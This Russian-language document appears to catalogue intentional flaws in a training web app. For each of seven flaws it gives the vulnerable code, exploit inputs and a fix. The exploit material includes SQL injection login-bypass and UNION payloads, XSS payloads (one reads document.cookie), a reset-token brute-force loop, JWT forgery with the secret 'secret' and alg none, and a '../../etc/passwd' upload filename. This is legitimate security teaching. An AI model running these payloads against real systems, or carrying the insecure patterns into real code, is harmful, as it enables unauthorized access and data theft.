# 🚨 ДОКУМЕНТАЦИЯ УЯЗВИМОСТЕЙ

## ⚠️ ВНИМАНИЕ
Это учебное приложение содержит **НАМЕРЕННЫЕ** уязвимости безопасности.
**НЕ ИСПОЛЬЗУЙТЕ** этот код в реальных проектах!

---

## 📋 СПИСОК УЯЗВИМОСТЕЙ

### 1. SQL Injection (SQLi)
**Расположение:** `/api/login`, `/api/search`

**Описание:**
Используется конкатенация строк вместо параметризованных запросов.

**Уязвимый код:**
```python
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{hash_password(password)}'"
cursor.execute(query)
```

**Эксплуатация:**
```bash
# Обход аутентификации
username: admin' OR '1'='1' --
password: anything

# Извлечение данных
search: ' UNION SELECT id, username, password FROM users --
```

**Правильное решение:**
```python
cursor.execute(
    "SELECT * FROM users WHERE username = ? AND password = ?",
    (username, hashed_password)
)
```

---

### 2. Cross-Site Scripting (XSS)
**Расположение:** `/api/comments` (комментарии)

**Описание:**
Контент комментариев не санитизируется и отображается напрямую в HTML.

**Уязвимый код:**
```python
# Backend: никакой санитизации
cursor.execute('INSERT INTO comments (user_id, content) VALUES (?, ?)', (user_id, content))

# Frontend: dangerouslySetInnerHTML
<div dangerouslySetInnerHTML={{ __html: comment.content }} />
```

**Эксплуатация:**
```javascript
// Создать комментарий с:
<script>alert('XSS')</script>
<img src=x onerror="alert('XSS')">
<iframe src="javascript:alert('XSS')"></iframe>
```

**Правильное решение:**
```javascript
// Использовать текстовый контент
<div>{comment.content}</div>

// Или санитизировать на backend
import bleach
cleaned = bleach.clean(content)
```

---

### 3. Insecure Direct Object Reference (IDOR)
**Расположение:** `/api/profile/<user_id>`

**Описание:**
Нет проверки авторизации - любой пользователь может просматривать/редактировать чужие профили.

**Уязвимый код:**
```python
@app.route('/api/profile/<int:user_id>', methods=['GET'])
def get_profile(user_id):
    # Нет проверки: является ли текущий пользователь владельцем профиля
    cursor.execute('SELECT * FROM users WHERE id = ?', (user_id,))
```

**Эксплуатация:**
```bash
# Просмотр профиля другого пользователя
GET /api/profile/1
GET /api/profile/2
GET /api/profile/3
# Перебор всех ID

# Изменение чужого профиля
PUT /api/profile/5
{"bio": "Взломан!"}
```

**Правильное решение:**
```python
@app.route('/api/profile/<int:user_id>', methods=['GET'])
def get_profile(user_id):
    # Проверить JWT токен
    current_user = verify_jwt(request.headers.get('Authorization'))
    
    # Проверить права доступа
    if current_user['id'] != user_id:
        return jsonify({'error': 'Forbidden'}), 403
```

---

### 4. Слабое хеширование паролей (MD5 без соли)
**Расположение:** функция `hash_password()`

**Описание:**
Используется MD5 без соли - уязвимо к rainbow table атакам.

**Уязвимый код:**
```python
def hash_password(password):
    return hashlib.md5(password.encode()).hexdigest()
```

**Эксплуатация:**
```bash
# MD5 хеш легко взламывается
password: "123456"
MD5 hash: "e10adc3949ba59abbe56e057f20f883e"

# Поиск в rainbow tables
# https://crackstation.net/
# https://md5decrypt.net/
```

**Правильное решение:**
```python
import bcrypt

def hash_password(password):
    return bcrypt.hashpw(password.encode(), bcrypt.gensalt())

def verify_password(password, hashed):
    return bcrypt.checkpw(password.encode(), hashed)
```

---

### 5. Предсказуемые токены сброса пароля
**Расположение:** функция `generate_reset_token()`

**Описание:**
Токен генерируется на основе user_id и текущего времени.

**Уязвимый код:**
```python
def generate_reset_token(user_id):
    timestamp = int(time.time())
    token = hashlib.md5(f"{user_id}{timestamp}".encode()).hexdigest()
    return token
```

**Эксплуатация:**
```python
# Предсказать токен для user_id=1
import hashlib
import time

user_id = 1
for offset in range(-60, 60):  # ±60 секунд
    timestamp = int(time.time()) + offset
    token = hashlib.md5(f"{user_id}{timestamp}".encode()).hexdigest()
    print(f"Try: {token}")
```

**Правильное решение:**
```python
import secrets

def generate_reset_token(user_id):
    return secrets.token_urlsafe(32)
```

---

### 6. Слабый секрет JWT
**Расположение:** константа `JWT_SECRET = "secret"`

**Описание:**
Используется простой секрет "secret" для подписи JWT токенов.

**Уязвимый код:**
```python
JWT_SECRET = "secret"
token = jwt.encode(payload, JWT_SECRET, algorithm='HS256')
```

**Эксплуатация:**
```python
import jwt

# Легко подделать токен, зная секрет
payload = {
    'user_id': 1,  # Стать админом
    'username': 'admin',
    'exp': datetime.utcnow() + timedelta(hours=24)
}

token = jwt.encode(payload, 'secret', algorithm='HS256')
```

**Также поддерживается algorithm='none':**
```python
# Токен без подписи
token = jwt.encode(payload, '', algorithm='none')
```

**Правильное решение:**
```python
import secrets

JWT_SECRET = secrets.token_hex(32)  # Сильный случайный секрет

# Проверка только с одним алгоритмом
jwt.decode(token, JWT_SECRET, algorithms=['HS256'])
```

---

### 7. Отсутствие валидации загрузки файлов
**Расположение:** `/api/upload`

**Описание:**
Нет проверки типа, размера или содержимого загружаемых файлов.

**Уязвимый код:**
```python
filename = file.filename  # Не используется secure_filename!
filepath = os.path.join(app.config['UPLOAD_FOLDER'], filename)
file.save(filepath)
```

**Эксплуатация:**
```bash
# Загрузка вредоносного скрипта
filename: "../../etc/passwd"
filename: "shell.php"
filename: "<script>alert('xss')</script>.jpg"

# Загрузка исполняемых файлов
upload: malware.exe
upload: backdoor.py
```

**Правильное решение:**
```python
from werkzeug.utils import secure_filename

ALLOWED_EXTENSIONS = {'png', 'jpg', 'jpeg', 'gif'}
MAX_FILE_SIZE = 5 * 1024 * 1024  # 5MB

def allowed_file(filename):
    return '.' in filename and \
           filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

@app.route('/api/upload', methods=['POST'])
def upload_file():
    file = request.files['file']
    
    # Проверки
    if not allowed_file(file.filename):
        return jsonify({'error': 'Invalid file type'}), 400
    
    if file.content_length > MAX_FILE_SIZE:
        return jsonify({'error': 'File too large'}), 400
    
    filename = secure_filename(file.filename)
    # Дополнительно: переименовать в UUID
```

---

## 🧪 СЦЕНАРИИ ТЕСТИРОВАНИЯ

### Сценарий 1: SQL Injection для обхода входа
```bash
# Войти без пароля
POST /api/login
{
  "username": "admin' OR '1'='1' --",
  "password": "anything"
}
```

### Сценарий 2: XSS через комментарии
```bash
# Создать вредоносный комментарий
POST /api/comments
{
  "user_id": 1,
  "content": "<img src=x onerror='alert(document.cookie)'>"
}
```

### Сценарий 3: IDOR для доступа к чужим данным
```bash
# Перебрать профили
GET /api/profile/1
GET /api/profile/2
GET /api/profile/3
```

### Сценарий 4: Взлом MD5 хеша
```bash
# Получить хеш из БД (через SQL injection)
# Затем использовать online MD5 декодер
```

### Сценарий 5: Подделка JWT
```python
import jwt
fake_token = jwt.encode({'user_id': 1, 'username': 'admin'}, 'secret', algorithm='HS256')
```

---

## 📚 РЕКОМЕНДУЕМЫЕ МАТЕРИАЛЫ

- **OWASP Top 10**: https://owasp.org/www-project-top-ten/
- **SQL Injection**: https://portswigger.net/web-security/sql-injection
- **XSS**: https://owasp.org/www-community/attacks/xss/
- **IDOR**: https://portswigger.net/web-security/access-control/idor
- **Password Storage**: https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html

---

## ⚖️ ПРАВОВАЯ ОГОВОРКА

Это приложение создано **ИСКЛЮЧИТЕЛЬНО в образовательных целях**.
Использование техник из этого документа против реальных систем без разрешения **НЕЗАКОННО**.
Автор не несет ответственности за неправомерное использование этой информации.
